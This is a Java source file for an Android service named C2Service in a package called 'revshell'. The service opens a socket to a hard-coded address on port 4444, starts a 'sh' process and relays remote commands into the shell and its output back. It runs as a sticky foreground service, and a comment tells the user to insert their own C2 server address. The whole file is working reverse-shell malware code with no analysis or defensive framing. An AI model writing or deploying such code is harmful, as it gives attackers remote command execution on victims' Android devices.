package com.revshell;

import android.app.Service;
import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.content.Intent;
import android.os.Build;
import android.os.IBinder;

public class C2Service extends Service {
    private static final String CHANNEL_ID = "revshell_channel";
    
    @Override
    public void onCreate() {
        super.onCreate();
        
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            NotificationChannel channel = new NotificationChannel(
                CHANNEL_ID,
                "Reverse Shell Service",
                NotificationManager.IMPORTANCE_LOW
            );
            NotificationManager manager = getSystemService(NotificationManager.class);
            manager.createNotificationChannel(channel);
        }
        
        Notification notification = new Notification.Builder(this, CHANNEL_ID)
            .setContentTitle("Reverse Shell")
            .setContentText("C2 Service Running")
            .setSmallIcon(android.R.drawable.ic_menu_upload)
            .build();
        
        startForeground(1, notification);
    }
    
    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        // Start reverse shell connection
        startReverseShell();
        return START_STICKY;
    }
    
    private void startReverseShell() {
        new Thread(() -> {
            try {
                // Replace with your C2 server IP and port
                java.net.Socket socket = new java.net.Socket("192.168.240.1", 4444);
                java.io.BufferedReader reader = new java.io.BufferedReader(
                    new java.io.InputStreamReader(socket.getInputStream())
                );
                java.io.PrintWriter writer = new java.io.PrintWriter(socket.getOutputStream(), true);
                java.lang.Process process = Runtime.getRuntime().exec("sh");
                java.io.BufferedReader processReader = new java.io.BufferedReader(
                    new java.io.InputStreamReader(process.getInputStream())
                );
                java.io.PrintWriter processWriter = new java.io.PrintWriter(process.getOutputStream(), true);
                
                // Thread to read from C2 and write to shell
                new Thread(() -> {
                    try {
                        String line;
                        while ((line = reader.readLine()) != null) {
                            processWriter.println(line);
                            processWriter.flush();
                        }
                    } catch (Exception e) {
                        e.printStackTrace();
                    }
                }).start();
                
                // Read from shell and send to C2
                String line;
                while ((line = processReader.readLine()) != null) {
                    writer.println(line);
                    writer.flush();
                }
            } catch (Exception e) {
                e.printStackTrace();
            }
        }).start();
    }
    
    @Override
    public IBinder onBind(Intent intent) {
        return null;
    }
}
